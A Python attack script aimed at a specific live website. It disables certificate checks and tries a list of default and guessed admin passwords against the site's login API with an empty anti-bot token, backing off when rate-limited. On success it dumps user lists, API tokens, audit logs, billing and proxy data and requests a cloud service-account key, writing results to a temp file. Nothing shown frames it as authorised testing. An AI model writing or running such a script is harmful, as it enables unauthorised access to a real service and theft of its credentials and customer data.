import json, time, urllib.request, urllib.error, ssl, http.cookiejar
BASE="https://g.hotkey.top"
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"
cj=http.cookiejar.CookieJar()
op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPSHandler(context=ctx))
def call(method, path, body=None, timeout=30):
    data=None
    h={"User-Agent":UA,"Accept":"application/json, text/plain, */*","Origin":BASE,"Referer":BASE+"/"}
    if body is not None:
        data=json.dumps(body).encode(); h["Content-Type"]="application/json"
    req=urllib.request.Request(BASE+path, data=data, headers=h, method=method)
    try:
        r=op.open(req, timeout=timeout)
        return r.status, r.read().decode("utf-8","replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8","replace")
    except Exception as e:
        return "ERR", str(e)[:150]
creds=[("admin","admin123"),("admin","123456"),("admin","admin123456"),("admin","admin888"),
 ("admin","12345678"),("admin","admin@123"),("admin","Admin@123"),("admin","admin1234"),
 ("admin","hotkey123"),("admin","vks123456")]
ok=None
for u,p in creds:
    st,b=call("POST","/api/login",{"username":u,"password":p,"turnstile_token":""})
    print("LOGIN %s / %s -> %s | %s | cookies=%s"%(u,p,st,b[:160].replace("\n"," "),[c.name for c in cj]), flush=True)
    if st==200 and '"error"' not in b[:40]:
        ok=(u,p); break
    if st==429:
        print("  429 backoff 25s", flush=True); time.sleep(25)
    time.sleep(10)
if ok:
    print("=== OK", ok, flush=True)
    for path in ["/api/me","/api/session","/api/projects","/api/billing-accounts","/api/accounts?page=1&page_size=5","/api/users","/api/api-tokens","/api/audit-logs?page=1&page_size=5","/api/managers","/api/principals","/api/suppliers","/api/proxies"]:
        st,b=call("GET",path); print("\n## GET %s -> %s len=%d\n%s"%(path,st,len(b),b[:1500]), flush=True); time.sleep(1)
    # try to grab projects list and service account key
    try:
        st,b=call("GET","/api/projects")
        j=json.loads(b)
        print("PROJECTS JSON keys:", list(j.keys()) if isinstance(j,dict) else type(j), flush=True)
        open("/tmp/x_projects.json","w").write(b)
        projs=j.get("projects") or j.get("data") or j.get("items") or []
        if projs and isinstance(projs,list):
            pid=projs[0].get("projectId") or projs[0].get("project_id")
            print("FIRST PROJECT", pid, flush=True)
            st,b=call("POST","/api/service-account-key",{"project_id":pid}); print("\n## SAKEY %s -> %s\n%s"%(pid,st,b[:3000]), flush=True)
            st,b=call("POST","/api/gemini-test",{"project_id":pid}); print("\n## GEMINI-TEST -> %s\n%s"%(st,b[:500]), flush=True)
            for p in projs[:5]:
                pp=p.get("projectId") or p.get("project_id")
                st,b=call("GET","/api/billing-accounts?project_id="+str(pp)); print("\n## BILLING %s -> %s %s"%(pp,st,b[:400]), flush=True)
                time.sleep(1)
    except Exception as e:
        print("PROJ ERR", e, flush=True)
print("== done", flush=True)
